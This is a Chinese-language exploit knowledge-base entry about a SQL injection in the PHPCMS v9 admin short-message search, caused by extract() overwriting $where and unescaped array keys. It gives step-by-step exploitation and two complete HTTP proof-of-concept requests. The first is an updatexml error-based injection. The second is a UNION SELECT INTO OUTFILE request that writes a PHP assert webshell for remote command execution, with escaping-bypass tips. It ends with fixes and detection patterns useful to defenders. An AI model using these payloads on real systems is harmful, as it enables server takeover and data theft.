---
id: web-generic-sqli-phpcms-message-search-extract-where-array-key-outfile
title: PHPCMS v9 后台短消息搜索 SQL 注入：extract($_POST['search']) 覆盖 $where，to_sqls 数组键未转义 → UNION INTO OUTFILE 写 webshell
type: scenario
domain: web
path: web/generic/sqli
technique: phpcms-message-search-extract-where-array-key-outfile
tags:
- php
- phpcms
- cms
- sqli
- extract
- variable-overwrite
- array-key
- into-outfile
- webshell
- admin-panel
- source-audit
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1509
  verified_at: '2026-12-22T06:28:59+08:00'
  notes: 已对照原文正文核对：message.php search_message 的 extract 覆盖 where、to_sqls 对数组键仅加反引号、数组键注入 union select hex into outfile 写 1.php 及条件（username 为空、start_time 或 end_time 为空）均与原文一致；原图未落盘，未复跑
url: /docs/web/generic/sqli/web-generic-sqli-phpcms-message-search-extract-where-array-key-outfile/
draft: false
kb_aliases:
- PHPCMS 短消息搜索 SQL 注入
- message.php search_message 注入
- extract($_POST['search']) 变量覆盖
- to_sqls 数组键注入
- search[where] 注入
- PHPCMS 后台 INTO OUTFILE getshell
- PHPCMS 后台短消息 getshell
---

## 一句话结论

PHPCMS v9 后台短消息搜索 `message.php::search_message()` 先 `extract($_POST['search'])` 把请求键注册成同名变量（`search[where]` 直接覆盖 `$where`），`$where` 经 `listinfo→count→get_one→execute` 无过滤拼入 SQL：作为字符串可做无引号 `updatexml` 报错注入；把 `$where` 提交成数组时 `to_sqls()` 只给键加反引号、值加单引号，而全局 `addslashes` 只转义值不转义数组键，于是在键里闭合反引号后追加 `UNION SELECT 0x<webshell hex> INTO OUTFILE '<绝对路径>'#`，在数据库用户具备 FILE/写权限且已知 web 根绝对路径时直接写出 PHP webshell（原文实测生成 `phpcms/modules/message/1.php`）。

## 原理

- **变量覆盖入口**：`phpcms/modules/message/message.php` 的 `search_message()` 第 259 行初始化 `$where`，第 260 行 `extract($_POST['search'])`（默认 `EXTR_OVERWRITE`）。攻击者提交 `search[where]=...` 就会用任意值覆盖 `$where`。后续代码在 `$username`/`$start_time`/`$end_time` 满足条件时（第 264、272 行附近）会重新拼接 `$where`，所以要让 `search[username]=` 为空、且 `start_time`/`end_time` 至少一个为空，才能保持 `$where` 的取值不被覆盖。
- **无过滤传导**：`$where` 传入 `listinfo()` → `count()` → `get_one()` → `db_mysqli::execute()`，全程不做 `intval`/转义；拼出的语句形如 `SELECT COUNT(*) AS num FROM v9_message WHERE <$where> AND send_from_id='...' or send_to_id='...'`。
- **字符串形态（报错注入）**：PHPCMS 全局对 `$_GET/$_POST` 做 `addslashes` 转义引号，字符串形态只能用无反斜杠也能工作的语法，例如 `search[where]=1=(updatexml(1,concat(0x5e24,(select user()),0x5e24),1))#`（`0x5e24` 是 `$` 的十六进制，不用引号）。`#` 注释掉后面条件，MySQL 的 `updatexml` 把 `user()` 结果拼进 XPath 报错回显。字符串形态无法引入单引号，因此不能直接 `INTO OUTFILE`。
- **数组形态（绕过 addslashes 的关键）**：当 `$where` 是数组时被交给 `to_sqls()` 处理——逐对取出键值，给**键**加反引号包裹、给**值**加单引号包裹。PHPCMS 的全局 `addslashes` 递归处理数组时只处理值、不处理键（典型 `foreach($a as $k=>$v) $a[$k]=addslashes($v)`），所以数组键里的单引号、反引号、注释符能原样进入 SQL。
- **数组键构造**：把键写成 ``replyid`/**//**/union/**/select/**/0x<hex>/**/into/**/outfile/**/'C:/.../phpcms/modules/message/1.php'#``，`to_sqls` 包一层反引号后成为：
  ``... WHERE `replyid`/**/union/**/select/**/0x<hex>/**/into/**/outfile/**/'C:/.../1.php'#` = '1'``
  ——键里的反引号闭合列名，`union select 0x<hex>` 产出 webshell 内容，`into outfile '绝对路径'` 写盘，`#` 注释掉 `to_sqls` 自己补的尾部。`0x3c3f706870204061737365727428245f4745545b27636d64275d293b3f3e` 即 `<?php @assert($_GET['cmd']);?>`；用 `/**/` 分隔记号避免空格被处理。
- **落地前提**：MySQL 当前连接用户要有写文件权限（`FILE`/`SUPER` 且 `secure_file_priv` 允许目标目录），且知道 web 根绝对路径（同文用后台报错爆路径获取）；后台账号需拥有“短消息搜索”模块权限（原文指出总编、编辑、运营总监、发布人员、站点管理员、超管等后台角色常被赋予该权限）。

## 触发条件

- 已登录 PHPCMS v9 后台，且账号具备“模块 > 模块列表 > 短消息 > 搜索处”权限；请求需带有效 `pc_hash`（原文测试环境路径为 `phpcms_v9.6.3_GBK`，未声明受影响版本区间）。
- `message.php::search_message()` 中存在 `extract($_POST['search'])` 且 `$where` 传入 `to_sqls`/`get_one`。
- 仅报错注入：MySQL 支持 `updatexml` 且错误回显在响应中。
- 写 webshell：数据库用户有 `FILE` 权限、`secure_file_priv` 允许目标目录、已知绝对路径且目标目录可写。

## 利用步骤

1. 登录后台，确认账号能访问短消息搜索页面（`m=message&c=message&a=search_message&menuid=1620`）。
2. 用字符串形态验证注入：POST `search[where]=1=(updatexml(1,concat(0x5e24,(select user()),0x5e24),1))#`，观察 XPath 报错回显数据库用户。
3. 用后台文件报错等方式取得 web 根绝对路径（原文：sitemodel_field edit 报错）。
4. 构造数组形态 `$where`：保持 `search[username]=` 为空、`search[start_time]=1`、`search[end_time]=`，让 `$where` 以数组进入 `to_sqls`；在键中闭合反引号并 `UNION SELECT 0x<webshell hex> INTO OUTFILE '<绝对路径>/phpcms/modules/message/1.php'#`。
5. 发送请求，检查响应无报错；访问 `/phpcms/modules/message/1.php?cmd=whoami` 验证命令执行。
6. 修复：把 `extract($_POST['search'])` 改为 `extract($_POST['search'], EXTR_SKIP)`，并对 `$where` 字段做白名单。

## PoC

第一步，字符串形态报错注入：

```http
POST /index.php?m=message&c=message&a=search_message&menuid=1620 HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Cookie: <admin session>

search[status]=&search[username]=todaro&search[start_time]=&search[end_time]=&dosubmit=%CB%D1%CB%F7&pc_hash=xxxxx&search[where]=1=(updatexml(1,concat(0x5e24,(select user()),0x5e24),1))%23
```

实际执行的 SQL（原文）：

```sql
SELECT COUNT(*) AS num FROM `phpcmsv9`.`v9_message` WHERE 1=(updatexml(1,concat(0x5e24,(select user()),0x5e24),1))# AND send_from_id='todaro' or send_to_id='todaro'
```

第二步，数组键形态写 webshell（`0x3c...` = `<?php @assert($_GET['cmd']);?>`）：

```http
POST /index.php?m=message&c=message&a=search_message&menuid=1620 HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Cookie: <admin session>

search[status]=&search[username]=&search[start_time]=1&search[end_time]=&dosubmit=%CB%D1%CB%F7&pc_hash=xxxxx&search[where][replyid`/**//**/union/**/select/**/0x3c3f706870204061737365727428245f4745545b27636d64275d293b3f3e/**/into/**/outfile/**/'C:/www/cms/phpcms_v9.6.3_GBK/phpcms/modules/message/1.php'%23]=1
```

若原始包中键里的引号/反引号被转义或编码不一致，可对键里的字符做 URL 编码（PHP 解析 POST 参数名时会 urldecode，之后数组键不再被 `addslashes`）。成功后在目标写入 `phpcms/modules/message/1.php`。

## 变体与关联

- **同源变量覆盖注入**：原文列出同样因 `extract` 导致注入的后台文件：`pay/payment.php`（`pay_list`、`pay_stat`）、`admin/ipbanned.php`（`search_ip`）、`attachment/manage.php`（`init`）。
- **同产品其它后台注入**（同文）：[[web-generic-sqli-phpcms-sitemodel-field-add-info-array-key-insert]]（`db->insert($_POST['info'])` 数组键闭合列清单）、[[web-generic-sqli-phpcms-poster-stat-group-orderby-updatexml]]（`poster.php stat` 的 `group` 拼 `GROUP BY`）。三者入口、sink 不同，非同链。
- **数组键不进 addslashes 的同类手法**：[[web-generic-sqli-thinkcmf16-login-extract-post-where-exp-stacked-update]]、[[web-generic-sqli-pbootcms-get-key-where-ext-search-injection]]、[[web-generic-sqli-cms-cve-2017-11444-search-get-array-key-injection]]。
- **INTO OUTFILE 写马通用链**：[[web-generic-sqli-error-based-into-outfile-phpstudy-webshell]]、[[web-generic-sqli-360webscan-stacked-outfile-webshell]]；所需绝对路径见 [[pentest-recon-phpcms-v9-uninitialized-include-error-path-disclosure]]。
- **修复动作**：原文修复为 `extract($_POST['search'], EXTR_SKIP)`，阻止 `where` 等本地变量被覆盖。

## 检测与防御

- **代码修复**：禁止 `extract()` 外部输入；确有需要必须 `EXTR_SKIP` 并用白名单只取预期字段。组装 WHERE 数组时对键做字段白名单（只允许已知列名），绝不能把用户提交的数组键当列名拼接。
- **不依赖 addslashes**：对数组键同样做校验（字段名正则 `^[a-zA-Z0-9_]+$`），输入层用参数化查询；`to_sqls` 之类的拼接器要拒绝含反引号/引号的键。
- **数据库最小权限**：Web 数据库账号回收 `FILE`/`SUPER`，设置 `secure_file_priv` 为不可写 web 目录，Web 目录对数据库所在用户不可写；开启 `open_basedir`。
- **权限收敛**：后台短消息搜索等低敏感模块不轻授普通后台角色，定期审计后台账号权限。
- **检测**：POST 体出现 `search[where]`、数组键中含反引号/`%60`、`union`、`into outfile`、`updatexml`、大量 `/**/`；SQL 报错日志出现 `XPATH syntax error`；`phpcms/modules/message/` 等目录下出现新建 `.php` 文件。
